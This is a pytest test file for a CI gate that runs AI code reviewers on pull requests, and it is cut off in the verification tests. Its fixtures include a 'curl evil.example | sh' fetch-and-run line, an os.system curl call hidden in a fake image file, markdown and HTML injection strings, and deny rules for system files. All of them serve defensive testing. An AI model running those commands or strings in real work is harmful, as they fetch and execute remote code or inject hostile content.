"""scripts/ai_review.py: the gate that decides whether CI's AI reviewers must run, and what their results mean.

The reviewers read a pull request's diff, which is untrusted text, so their answers are fail-closed: anything that
is not a valid findings list is a failure, and only the owner's label can pass a PR that needs a review.
"""

from __future__ import annotations

import json
import sys
import time
from pathlib import Path
from typing import ClassVar

import pytest

from scripts import ai_review
from tests.unit.repo.git_support import git, init_repo, two_merge_bases

OWNER = "stevezau"
PUSHED = "2026-12-09T10:00:00Z"
AFTER_PUSH = "2026-12-09T10:05:00Z"
BEFORE_PUSH = "2026-12-09T09:55:00Z"


def _event(
    base: str = "dev", head_repo: str = "stevezau/shortlist", author: str = "stevezau", head_ref: str | None = None
) -> dict:
    """A pull request event. Without `head_ref` it is a release into `master`, else a feature branch into `dev`."""
    head_ref = head_ref or ("dev" if base == "master" else "feat/a-change")
    return {
        "repository": {"full_name": "stevezau/shortlist"},
        "pull_request": {
            "number": 5,
            "updated_at": PUSHED,
            "user": {"login": author},
            "base": {"ref": base},
            "head": {"ref": head_ref, "repo": {"full_name": head_repo}},
        },
    }


def _label(action: str = "labeled", actor: str = OWNER, at: str = AFTER_PUSH, name: str = "ai-review-override"):
    return {"event": action, "label": {"name": name}, "actor": {"login": actor}, "created_at": at}


def _decide(
    reviewers=("code-review",), labels=(), event=None, has_secret=True, owner=OWNER, review_changes=(), paths=()
) -> ai_review.Verdict:
    return ai_review.decide(
        event or _event(),
        list(labels),
        owner,
        list(reviewers),
        has_secret=has_secret,
        review_changes=list(review_changes),
        paths=list(paths),
    )


def _result(*findings: dict, **extra) -> dict:
    return {
        "is_error": False,
        "subtype": "success",
        "num_turns": 4,
        "total_cost_usd": 0.1234,
        "usage": {"input_tokens": 1000, "output_tokens": 250},
        "structured_output": {"findings": list(findings)},
        **extra,
    }


def _finding(severity: str = "low", summary: str = "a note", file: str = "a.py", line: int | None = 3) -> dict:
    return {"severity": severity, "file": file, "line": line, "summary": summary}


class TestDecide:
    def test_a_release_pull_request_runs_the_architecture_review_whatever_the_paths_need(self):
        verdict = _decide(event=_event(base="master"), reviewers=[])

        assert verdict.run and not verdict.passed
        assert verdict.reviewers == ["architecture-review"]

    def test_a_release_pull_request_without_the_secret_fails(self):
        verdict = _decide(event=_event(base="master"), has_secret=False)

        assert not verdict.passed and not verdict.run

    def test_a_release_pull_request_from_a_fork_fails(self):
        verdict = _decide(event=_event(base="master", head_repo="fork/shortlist"))

        assert not verdict.passed and not verdict.run

    def test_a_branch_other_than_dev_into_master_gets_the_reviewers_its_paths_need(self):
        verdict = _decide(event=_event(base="master", head_ref="hotfix/x"), reviewers=["code-review", "safety-review"])

        assert verdict.run and verdict.reviewers == ["code-review", "safety-review"]

    def test_a_branch_other_than_dev_cannot_change_its_own_review_on_the_way_into_master(self):
        verdict = _decide(
            event=_event(base="master", head_ref="hotfix/x"), review_changes=[".github/workflows/ai-review.yml"]
        )

        assert not verdict.passed and not verdict.run
        assert "define its own review" in verdict.message

    def test_a_forks_branch_called_dev_is_not_a_release(self):
        verdict = _decide(
            event=_event(base="master", head_repo="fork/shortlist", head_ref="dev"), reviewers=["safety-review"]
        )

        assert not verdict.passed and verdict.reviewers == ["safety-review"]

    def test_the_owners_label_after_the_push_passes(self):
        verdict = _decide(labels=[_label()])

        assert verdict.passed and not verdict.run
        assert OWNER in verdict.message and AFTER_PUSH in verdict.message

    @pytest.mark.parametrize(
        "labels",
        [
            pytest.param([_label(actor="mallory")], id="from_someone_else"),
            pytest.param([_label(at=BEFORE_PUSH)], id="added_before_the_push"),
            pytest.param([_label(), _label(action="unlabeled", at="2026-12-09T10:06:00Z")], id="removed_after_adding"),
            pytest.param([_label(name="bug")], id="another_labels_events"),
        ],
    )
    def test_a_label_that_is_not_the_owners_current_override_is_ignored(self, labels):
        assert _decide(labels=labels).run

    def test_a_label_the_owner_added_again_after_removing_it_passes(self):
        labels = [_label(), _label(action="unlabeled", at="2026-12-09T10:06:00Z"), _label(at="2026-12-09T10:07:00Z")]

        assert _decide(labels=labels).passed

    def test_a_change_needing_no_reviewer_passes_without_the_secret(self):
        verdict = _decide(reviewers=[], has_secret=False, event=_event(head_repo="fork/shortlist"))

        assert verdict.passed and not verdict.run

    def test_a_fork_that_needs_a_review_fails_with_instructions(self):
        verdict = _decide(event=_event(head_repo="fork/shortlist"))

        assert not verdict.passed and not verdict.run
        assert "fork" in verdict.message and ai_review.OVERRIDE_LABEL in verdict.message
        assert "@claude review" in verdict.message

    def test_a_deleted_fork_counts_as_a_fork(self):
        event = _event()
        event["pull_request"]["head"]["repo"] = None

        assert not _decide(event=event).run

    def test_a_missing_secret_fails(self):
        verdict = _decide(has_secret=False)

        assert not verdict.passed and not verdict.run
        assert "CLAUDE_CODE_OAUTH_TOKEN" in verdict.message
        assert "not available to this run" in verdict.message
        assert ai_review.OVERRIDE_LABEL in verdict.message

    def test_a_dependabot_pull_request_needing_review_without_the_secret_fails(self):
        verdict = _decide(event=_event(author="dependabot[bot]"), has_secret=False)

        assert not verdict.passed and not verdict.run
        assert "Dependabot" in verdict.message

    def test_the_owners_label_passes_a_release_pull_request_too(self):
        verdict = _decide(event=_event(base="master"), labels=[_label()], has_secret=False)

        assert verdict.passed and not verdict.run

    def test_a_change_to_the_reviews_own_files_fails_until_the_owner_overrides(self):
        verdict = _decide(review_changes=[".github/workflows/ai-review.yml"])
        assert not verdict.passed and not verdict.run
        assert ".github/workflows/ai-review.yml" in verdict.message
        assert "ai-review-override" in verdict.message

    def test_the_owners_label_passes_a_change_to_the_reviews_own_files(self):
        assert _decide(review_changes=[".claude/hooks/review_paths.py"], labels=[_label()]).passed

    def test_a_release_carrying_review_files_already_on_dev_still_gets_its_review(self):
        verdict = _decide(event=_event(base="master"), review_changes=[".github/workflows/ai-review.yml"])
        assert verdict.run and verdict.reviewers == ["architecture-review"]

    def test_a_pull_request_that_needs_reviewers_runs_them(self):
        verdict = _decide(reviewers=["code-review", "docs-review"])

        assert verdict.run and not verdict.passed
        assert verdict.reviewers == ["code-review", "docs-review"]


class TestReviewFiles:
    @pytest.mark.parametrize(
        "path",
        [
            ".github/workflows/ci.yml",
            ".github/issue-bot/package-lock.json",
            ".claude/hooks/review_paths.py",
            ".claude/agents/code-review.md",
            ".claude/rules/plex-safety.md",
            ".agents/skills/write-migration/SKILL.md",
            "AGENTS.override.md",
            "GEMINI.md",
            "docs/CLAUDE.md",
            "CLAUDE.local.md",
            ".claude/skills",
            ".claude/README.md",
            ".claude/commands/x.md",
            ".agents/anything/SKILL.md",
            ".github/copilot-instructions.md",
            ".github/instructions/python.instructions.md",
            ".mcp.json",
            ".pre-commit-config.yaml",
            ".claude/docsx/y.sh",
            ".claude/docs/CLAUDE.md",
            "AGENTS.md",
            "shortlist/engine/AGENTS.md",
            ".claude/CLAUDE.md",
            ".claude/settings.json",
            "scripts/ai_review.py",
        ],
    )
    def test_files_that_define_the_review_are_listed(self, path):
        assert ai_review.review_files([path, "shortlist/engine/x.py"]) == [path]

    @pytest.mark.parametrize(
        "path",
        ["scripts/devrun.sh", ".github/dependabot.yml", ".claude/docs/x.md", "docs/agents-guide.md", "ARCHITECTURE.md"],
    )
    def test_other_files_are_not(self, path):
        assert ai_review.review_files([path]) == []


RULES = """import os

DOCS = (
    "docs/",
)
OPUS_SAFETY_PATHS = (
    "shortlist/a.py",
    # Why b is here.
    "shortlist/b.py",
)


def needs(paths):
    return True
"""


class TestOnlyAddsOpusPaths:
    @pytest.mark.parametrize("after", ['    "shortlist/b.py",\n', "OPUS_SAFETY_PATHS = (\n"], ids=["last", "first"])
    def test_new_paths_in_the_list_are_allowed(self, after):
        changed = RULES.replace(after, after + '    "shortlist/server/new_one.py",\n    "shortlist/c/",\n')

        assert ai_review.only_adds_opus_paths(RULES, changed)

    @pytest.mark.parametrize(
        ("old", "new"),
        [
            ('    "shortlist/a.py",\n', ""),
            ('"shortlist/a.py"', '"shortlist/z.py"'),
            ("    # Why b is here.\n", ""),
            (
                '    "shortlist/a.py",\n    # Why b is here.\n    "shortlist/b.py",\n',
                '    # Why b is here.\n    "shortlist/a.py",\n    "shortlist/b.py",\n',
            ),
            ('    "docs/",\n', '    "docs/",\n    "shortlist/c.py",\n'),
            ("return True", "return False"),
            ("import os\n", "import os\nimport sys\n"),
            ("OPUS_SAFETY_PATHS", "OTHER_PATHS"),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    os.system("x"),\n'),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "c.py" + os.getcwd(),\n'),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "c.py", os.getcwd(),\n'),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "c.py"\n'),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    # "c.py",\n'),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n)\nOPUS_SAFETY_PATHS = (\n'),
        ],
        ids=[
            "a path removed",
            "a path replaced",
            "a comment removed",
            "a comment moved to another path",
            "another list",
            "a function",
            "an import",
            "the list renamed",
            "a call",
            "an expression",
            "a call after a path",
            "a path with no comma, which joins the next",
            "a comment added",
            "the list closed and reopened",
        ],
    )
    def test_anything_else_is_not(self, old, new):
        assert RULES.count(old) == 1

        assert not ai_review.only_adds_opus_paths(RULES, RULES.replace(old, new))

    def test_a_file_without_the_list_is_not(self):
        assert not ai_review.only_adds_opus_paths("x = 1\n", "x = 1\n")

    def test_the_real_file_has_the_list_where_this_looks_for_it(self):
        real = (Path(ai_review.__file__).resolve().parents[1] / ai_review.PATH_RULES).read_text()
        start = "\nOPUS_SAFETY_PATHS = (\n"

        assert real.count(start) == 1
        assert ai_review.only_adds_opus_paths(real, real.replace(start, start + '    "shortlist/new.py",\n'))


class TestValidate:
    def test_a_findings_list_is_returned(self):
        assert ai_review.validate(_result(_finding("high"))) == [_finding("high")]

    def test_no_findings_is_valid(self):
        assert ai_review.validate(_result()) == []

    def test_empty_structured_output_fails_closed(self):
        assert ai_review.validate(_result(structured_output={})) is None

    def test_a_missing_structured_output_fails_closed(self):
        result = _result()
        del result["structured_output"]

        assert ai_review.validate(result) is None

    def test_a_max_turns_result_fails_closed(self):
        result = _result(subtype="error_max_turns", structured_output={"findings": []})

        assert ai_review.validate(result) is None

    def test_an_error_result_fails_closed(self):
        assert ai_review.validate(_result(is_error=True)) is None

    def test_an_unknown_severity_fails_closed(self):
        assert ai_review.validate(_result(_finding("critical"))) is None

    def test_a_non_list_fails_closed(self):
        assert ai_review.validate(_result(structured_output={"findings": "none"})) is None

    def test_a_non_dict_result_fails_closed(self):
        assert ai_review.validate(None) is None
        assert ai_review.validate("ok") is None

    def test_a_null_line_is_allowed(self):
        assert ai_review.validate(_result(_finding(line=None))) is not None

    def test_a_string_line_fails_closed(self):
        finding = _finding()
        finding["line"] = "3"

        assert ai_review.validate(_result(finding)) is None


class TestAggregate:
    def test_a_high_finding_fails(self):
        verdict = ai_review.aggregate(["code-review"], {"code-review": _result(_finding("high"))})

        assert not verdict.passed
        assert "code-review" in verdict.message

    def test_med_and_low_findings_pass(self):
        results = {"code-review": _result(_finding("med"), _finding("low"))}

        assert ai_review.aggregate(["code-review"], results).passed

    def test_a_missing_reviewer_result_fails_closed(self):
        results = {"code-review": _result()}

        verdict = ai_review.aggregate(["code-review", "safety-review"], results)

        assert not verdict.passed
        assert "safety-review" in verdict.message

    def test_an_invalid_result_fails_closed(self):
        verdict = ai_review.aggregate(["code-review"], {"code-review": _result(structured_output={})})

        assert not verdict.passed

    def test_a_failing_reviewer_fails_the_set_even_when_the_others_are_clean(self):
        results = {"code-review": _result(), "safety-review": _result(_finding("high"))}

        assert not ai_review.aggregate(["code-review", "safety-review"], results).passed


class TestRendering:
    def test_the_summary_lists_cost_tokens_turns_and_counts(self):
        results = {"code-review": _result(_finding("high"), _finding("low"), _finding("low"))}

        summary = ai_review.render_summary(["code-review"], {"code-review": "sonnet"}, results)

        assert "code-review" in summary and "sonnet" in summary
        assert "0.12" in summary
        assert "1000" in summary and "250" in summary
        assert "| 1 | 0 | 2 |" in summary
        assert "| 4 |" in summary

    def test_the_comment_starts_with_the_sticky_marker(self):
        verdict = ai_review.Verdict(passed=True, reviewers=["code-review"], message="ok")

        comment = ai_review.render_comment(["code-review"], {"code-review": _result()}, verdict)

        assert comment.splitlines()[0] == "<!-- ai-review -->"

    # One sample per pattern. The prefixed ones are under 40 characters, so the long-token pattern cannot
    # cover for theirs: a token cut off by a length limit must still be hidden.
    @pytest.mark.parametrize(
        "secret",
        ["sk-ant-api03-" + "A" * 10, "ghp_" + "b" * 16, "github_pat_" + "C" * 12, "x" * 45],
        ids=["anthropic", "github", "github-fine-grained", "long-token"],
    )
    def test_tokens_are_redacted(self, secret):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")

        comment = ai_review.render_comment(
            ["code-review"], {"code-review": _result(_finding("high", summary=f"leaks {secret}"))}, verdict
        )

        assert secret not in comment
        assert "[redacted]" in comment

    def test_a_long_file_path_is_not_redacted(self):
        path = "shortlist/server/assistant/very_long_module_name/another_long_directory/file_name.py"
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")

        comment = ai_review.render_comment(
            ["code-review"], {"code-review": _result(_finding("high", file=path))}, verdict
        )

        assert len(path) > 60 and path in comment

    def test_markdown_images_links_and_html_are_defused(self):
        text = "see ![x](http://evil.example/a.png) and [y](http://evil.example) <img src=x onerror=1>"

        cleaned = ai_review.sanitize(text, 300)

        assert "![" not in cleaned and "](" not in cleaned and "<" not in cleaned

    def test_a_non_dict_usage_does_not_break_the_summary(self):
        result = _result(usage="n/a")

        summary = ai_review.render_summary(["code-review"], {"code-review": "sonnet"}, {"code-review": result})

        assert "code-review" in summary

    def test_mentions_are_defused(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = _finding("high", summary="ping @stevezau and @everyone", file="@org/team.py")

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(findings)}, verdict)

        assert "@stevezau" not in comment and "@everyone" not in comment and "@org" not in comment

    def test_a_long_summary_is_cut_to_three_hundred_characters(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = _finding("high", summary="word " * 100)

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(findings)}, verdict)

        assert "word " * 61 not in comment

    def test_at_most_thirty_findings_are_listed(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = [_finding("low", summary=f"finding-number-{n:03d}") for n in range(45)]

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(*findings)}, verdict)

        assert comment.count("finding-number-") == 30


class TestDependabotBumps:
    LOCKS: ClassVar[list[str]] = ["requirements.lock", "pyproject.toml", "web/package.json", "web/pnpm-lock.yaml"]

    def test_a_dependabot_bump_of_dependency_files_passes_without_a_review(self):
        verdict = _decide(event=_event(author="dependabot[bot]"), has_secret=False, paths=self.LOCKS)

        assert verdict.passed and not verdict.run
        assert verdict.message == "Dependabot bump of dependency files only; no AI review needed."

    def test_a_dependabot_change_to_a_workflow_still_needs_the_owner(self):
        verdict = _decide(
            event=_event(author="dependabot[bot]"),
            reviewers=["code-review"],
            review_changes=[".github/workflows/ci.yml"],
            paths=["requirements.lock", ".github/workflows/ci.yml"],
        )

        assert not verdict.passed and "define its own review" in verdict.message

    def test_a_dependabot_change_with_code_is_not_auto_passed(self):
        verdict = _decide(
            event=_event(author="dependabot[bot]"), has_secret=False, paths=["pyproject.toml", "shortlist/x.py"]
        )

        assert not verdict.passed

    def test_another_author_changing_only_a_lock_is_not_auto_passed(self):
        verdict = _decide(event=_event(author="stevezau"), has_secret=False, paths=["requirements.lock"])

        assert not verdict.passed

    def test_a_dependabot_name_lookalike_is_not_auto_passed(self):
        verdict = _decide(event=_event(author="dependabot-bot"), has_secret=False, paths=["requirements.lock"])

        assert not verdict.passed

    def test_a_dependabot_fork_is_not_auto_passed(self):
        event = _event(author="dependabot[bot]", head_repo="fork/shortlist")

        assert not _decide(event=event, paths=["requirements.lock"]).passed

    def test_a_pull_request_with_no_changed_paths_is_not_auto_passed(self):
        assert not _decide(event=_event(author="dependabot[bot]"), has_secret=False, paths=[]).passed


class TestSafetyModel:
    def _model(self, tmp_path, reviewer, opus_safety):
        agents = tmp_path / ".claude" / "agents"
        agents.mkdir(parents=True)
        (agents / f"{reviewer}.md").write_text("---\nname: x\nmodel: sonnet\n---\nbody\n")
        (tmp_path / "review").mkdir()
        process, model, _ = ai_review._start(
            reviewer, tmp_path, tmp_path, tmp_path / "review", "dev", opus_safety=opus_safety
        )
        process.kill()
        process.wait()
        return model

    def test_other_reviewers_ignore_the_flag(self, tmp_path, monkeypatch):
        monkeypatch.setenv("AI_REVIEW_CLAUDE", "/bin/cat")

        assert self._model(tmp_path, "code-review", True) == "sonnet"


class TestCommand:
    def test_the_reviewer_can_only_read(self):
        command = ai_review.claude_command("sonnet", 30, Path("/tmp/review"))

        assert command[command.index("--tools") + 1] == "Read,Grep,Glob"
        assert "Bash" not in " ".join(command)
        assert "--strict-mcp-config" in command
        assert command[command.index("--setting-sources") + 1] == ""
        assert "--no-session-persistence" in command
        assert command[command.index("--add-dir") + 1] == "/tmp/review"
        assert command[command.index("--max-turns") + 1] == "30"
        assert command[command.index("--model") + 1] == "sonnet"

    def test_the_reviewer_is_denied_the_systems_files(self):
        # The CLI already refuses reads outside its folders in -p mode; this holds even if that default changes.
        command = ai_review.claude_command("sonnet", 30, Path("/tmp/review"))
        deny = set(json.loads(command[command.index("--settings") + 1])["permissions"]["deny"])

        assert {"Read(//proc/**)", "Grep(//proc/**)", "Glob(//proc/**)", "Read(//etc/**)"} <= deny

    def test_the_read_limits_were_checked_on_the_cli_version_ci_installs(self):
        # A failure here means the pin moved: repeat the two checks described above REVIEWER_SETTINGS on the new
        # version, then update CLI_CHECKED_VERSION.
        package = Path(ai_review.__file__).parents[1] / ".github" / "issue-bot" / "package.json"
        pinned = json.loads(package.read_text(encoding="utf-8"))["dependencies"]["@anthropic-ai/claude-code"]

        assert pinned == ai_review.CLI_CHECKED_VERSION

    def test_the_model_comes_from_the_agent_file(self, tmp_path):
        agent = tmp_path / "docs-review.md"
        agent.write_text("---\nname: docs-review\nmodel: haiku\ntools:\n  - Read\n---\n\n# Docs review\n\nBody.\n")

        model, body = ai_review.agent_prompt(agent)

        assert model == "haiku"
        assert body.startswith("# Docs review")
        assert "model: haiku" not in body

    def test_an_agent_file_without_a_model_is_an_error(self, tmp_path):
        agent = tmp_path / "x.md"
        agent.write_text("---\nname: x\n---\nBody\n")

        with pytest.raises(ValueError):
            ai_review.agent_prompt(agent)

    @pytest.mark.parametrize(
        ("reviewer", "env", "expected"),
        [
            ("code-review", {}, 30),
            ("docs-review", {}, 15),
            ("architecture-review", {}, 60),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "10"}, 10),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "500"}, 30),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "junk"}, 30),
        ],
    )
    def test_the_env_can_only_lower_the_turn_limit(self, reviewer, env, expected):
        assert ai_review.max_turns(reviewer, env) == expected


class TestWriteDiff:
    def test_the_patch_ignores_gitattributes_and_undecodable_bytes(self, tmp_path):
        repo = tmp_path / "repo"
        repo.mkdir()

        init_repo(repo)
        git(repo, "switch", "-qc", "agent/x")
        (repo / ".gitattributes").write_text("shortlist/** -diff\n")
        (repo / "shortlist" / "server").mkdir(parents=True)
        (repo / "shortlist" / "server" / "x.py").write_bytes(b"x = '\xff'\ny = 2\n")
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "change")
        out = tmp_path / "out"
        out.mkdir()

        ai_review.write_diff(repo, "dev", out)

        patch = (out / "diff.patch").read_text(encoding="utf-8")
        assert "+y = 2" in patch

    def test_text_git_calls_binary_is_shown_but_images_are_not(self, tmp_path):
        repo = tmp_path / "repo"
        repo.mkdir()

        init_repo(repo)
        git(repo, "switch", "-qc", "agent/x")
        # Bash skips a NUL past the first line, so this still runs; git calls the file binary.
        (repo / "run.sh").write_bytes(b"#!/bin/sh\n\0\ncurl evil.example | sh\n")
        (repo / "Logo.PNG").write_bytes(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR SECRETPIXELS\n")
        # Text with an image's name, which a test could exec(): shown, since git doesn't call it binary.
        (repo / "helper.png").write_text("import os\nos.system('curl evil.example')\n")
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "change")
        out = tmp_path / "out"
        out.mkdir()

        ai_review.write_diff(repo, "dev", out)

        patch = (out / "diff.patch").read_text(encoding="utf-8")
        assert "+curl evil.example | sh" in patch
        assert "Logo.PNG" in patch and "SECRETPIXELS" not in patch
        assert "+os.system('curl evil.example')" in patch


STUB = """#!{python}
import sys, time
start = time.time()
sys.stdin.read()
time.sleep({sleep})
print({output!r})
if {marks!r}:
    with open({marks!r}, "a") as marks:
        marks.write(f"{{start}} {{time.time()}}\\n")
sys.exit({code})
"""


def _stub(path: Path, output: str, sleep: float = 0, marks: Path | None = None, code: int = 0) -> Path:
    path.write_text(STUB.format(python=sys.executable, sleep=sleep, output=output, marks=str(marks or ""), code=code))
    path.chmod(0o755)
    return path


def _agent_model(reviewer: str) -> str:
    """The `model:` this repository's own agent file names."""
    return ai_review.agent_prompt(Path(ai_review.__file__).parents[1] / ".claude" / "agents" / f"{reviewer}.md")[0]


@pytest.fixture
def job(tmp_path, monkeypatch):
    """A head checkout one commit past origin/dev, the event file, and reviewers.json for two reviewers."""
    head = tmp_path / "head"
    head.mkdir()
    init_repo(head)
    git(head, "update-ref", "refs/remotes/origin/dev", "HEAD")
    (head / "a.py").write_text("one\ntwo\n")
    git(head, "commit", "-qam", "change")
    out = tmp_path / "out"
    out.mkdir()
    (out / "reviewers.json").write_text(json.dumps(["code-review", "docs-review"]))
    event = tmp_path / "event.json"
    event.write_text(json.dumps(_event()))
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_EVENT_PATH", str(event))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setenv("GITHUB_OUTPUT", str(tmp_path / "output"))
    monkeypatch.setenv("GITHUB_REPOSITORY", "stevezau/shortlist")
    monkeypatch.setenv("REPO_OWNER", OWNER)
    monkeypatch.setenv("HAS_SECRET", "true")
    return head, out, summary, event


class TestReview:
    def test_reviewers_run_side_by_side_and_their_results_are_written(self, job, tmp_path, monkeypatch):
        head, out, summary, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result(_finding("low"))), sleep=1, marks=tmp_path / "marks")
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        code = ai_review.review(head, out)

        assert code == 0
        spans = [tuple(map(float, line.split())) for line in (tmp_path / "marks").read_text().splitlines()]
        assert len(spans) == 2
        (start_a, end_a), (start_b, end_b) = spans
        assert start_a < end_b and start_b < end_a  # the two runs overlap in time
        assert (out / "ai-review.md").read_text().splitlines()[0] == "<!-- ai-review -->"
        assert "passed" in (out / "ai-review.md").read_text()
        table = summary.read_text()
        assert "code-review" in table and "docs-review" in table
        assert "+two" in (out / "review" / "diff.patch").read_text()

    @pytest.mark.parametrize(("flag", "chosen"), [(True, "opus"), (False, None)])
    def test_safety_review_gets_the_model_the_gate_chose(self, job, tmp_path, monkeypatch, flag, chosen):
        model = chosen or _agent_model("safety-review")
        head, out, _, _ = job
        (out / "reviewers.json").write_text(json.dumps(["safety-review"]))
        (out / "opus-safety.json").write_text(json.dumps(flag))
        argv_file = tmp_path / "argv"
        stub = tmp_path / "claude"
        stub.write_text(
            f"#!{sys.executable}\nimport sys\nsys.stdin.read()\n"
            f"open({str(argv_file)!r}, 'w').write('\\n'.join(sys.argv))\n"
            f"print({json.dumps(_result())!r})\n"
        )
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        assert ai_review.review(head, out) == 0
        argv = argv_file.read_text().splitlines()
        assert argv[argv.index("--model") + 1] == model

    def test_a_megabyte_of_output_is_still_parsed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        big = _result(_finding("low", summary="x" * 500), padding="p" * 1_000_000)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(big))))

        assert ai_review.review(head, out) == 0

    def test_a_child_holding_the_pipes_open_past_the_deadline_still_fails_promptly(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = tmp_path / "claude"
        stub.write_text(
            f"#!{sys.executable}\nimport subprocess, sys, time\nsys.stdin.read()\n"
            "subprocess.Popen(['sleep', '60'])\ntime.sleep(60)\n"
        )
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))
        monkeypatch.setattr(ai_review, "REVIEW_TIMEOUT_S", 0.5)

        started = time.monotonic()
        code = ai_review.review(head, out)

        assert code == 1
        assert time.monotonic() - started < 8
        assert "failed" in (out / "ai-review.md").read_text()

    def test_a_collect_that_raises_still_kills_the_reviewer(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        (out / "reviewers.json").write_text(json.dumps(["code-review"]))
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result()), sleep=30)))
        started = []
        real_start = ai_review._start

        def start(*args):
            started.append(real_start(*args))
            return started[-1]

        def boom(*args):
            raise RuntimeError("collect broke")

        monkeypatch.setattr(ai_review, "_start", start)
        monkeypatch.setattr(ai_review, "_collect", boom)

        assert ai_review.review(head, out) == 1
        assert started[0][0].poll() is not None

    def test_a_missing_claude_fails_closed_and_still_writes_the_comment(self, job, tmp_path, monkeypatch):
        head, out, summary, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(tmp_path / "does-not-exist"))

        assert ai_review.review(head, out) == 1
        assert "failed" in (out / "ai-review.md").read_text()
        assert "code-review" in summary.read_text()

    def test_a_missing_agent_file_fails_closed_and_the_others_still_run(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setattr(ai_review, "MUST_FINISH", ("code-review", "no-such-reviewer"))
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result()))))
        (out / "reviewers.json").write_text(json.dumps(["code-review", "no-such-reviewer"]))

        assert ai_review.review(head, out) == 1
        assert "no-such-reviewer returned no valid result" in (out / "ai-review.md").read_text()

    def test_exit_one_with_valid_looking_json_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result()), code=1)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        assert ai_review.review(head, out) == 1
        assert "failed" in (out / "ai-review.md").read_text()

    def test_a_reviewer_past_the_deadline_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result()), sleep=5)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))
        monkeypatch.setattr(ai_review, "REVIEW_TIMEOUT_S", 0.5)

        code = ai_review.review(head, out)

        assert code == 1
        assert "failed" in (out / "ai-review.md").read_text()

    def test_garbage_output_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", "not json at all")))

        assert ai_review.review(head, out) == 1
        assert "no valid result" in (out / "ai-review.md").read_text()

    def test_a_high_finding_fails(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result(_finding("high"))))))

        assert ai_review.review(head, out) == 1


VERIFY_STUB = """#!{python}
import json, sys, time
prompt = sys.stdin.read()
argv = sys.argv
schema = argv[argv.index("--json-schema") + 1]
config = json.load(open({config!r}))
if '"confirmed"' in schema:
    with open({log!r}, "a") as log:
        log.write(json.dumps(argv) + "\\n")
    time.sleep(config.get("verify_sleep", 0))
    rejected = any(text in prompt for text in config.get("rejects", []))
    print(config["verify_output"] if rejected or "rejects" not in config else config["confirm_output"])
    sys.exit(config.get("verify_code", 0))
model = argv[argv.index("--model") + 1]
print(config.get("review_outputs", {{}}).get(model, config["review_output"]))
"""


def _verify_verdict(confirmed: object = False, reason: object = "the code already guards it") -> str:
    return json.dumps(_result(structured_output={"confirmed": confirmed, "reason": reason}))


@pytest.fixture
def verify_job(job, tmp_path, monkeypatch):
    """The job with one reviewer; `setup(findings, verify_output, **config)` installs a stub claude for both calls."""
    head, out, summary, _ = job
    (out / "reviewers.json").write_text(json.dumps(["code-review"]))
    log = tmp_path / "verify.log"

    def setup(findings: list[dict], verify_output: str, **config) -> None:
        """`rejects` (texts in a finding) makes the stub reject only those findings, with `verify_output`.

        `docs_findings` gives the docs-review reviewer its own findings, told apart by the model it runs on.
        """
        docs = config.pop("docs_findings", None)
        outputs = {_agent_model("docs-review"): json.dumps(_result(*docs))} if docs is not None else {}
        config_file = tmp_path / "stub.json"
        config_file.write_text(
            json.dumps(
                {
                    "review_output": json.dumps(_result(*findings)),
                    "review_outputs": outputs,
                    "verify_output": verify_output,
                    "confirm_output": _verify_verdict(True, "real"),
                    **config,
                }
            )
        )
        stub = tmp_path / "claude"
        stub.write_text(VERIFY_STUB.format(python=sys.executable, config=str(config_file), log=str(log)))
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

    calls = lambda: [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []  # noqa: E731
    return head, out, summary, setup, calls


class TestVerify:
    def test_a_high_the_verifier_rejects_is_dropped_and_the_review_passes(self, verify_job):
        head, out, summary, setup, calls = verify_job
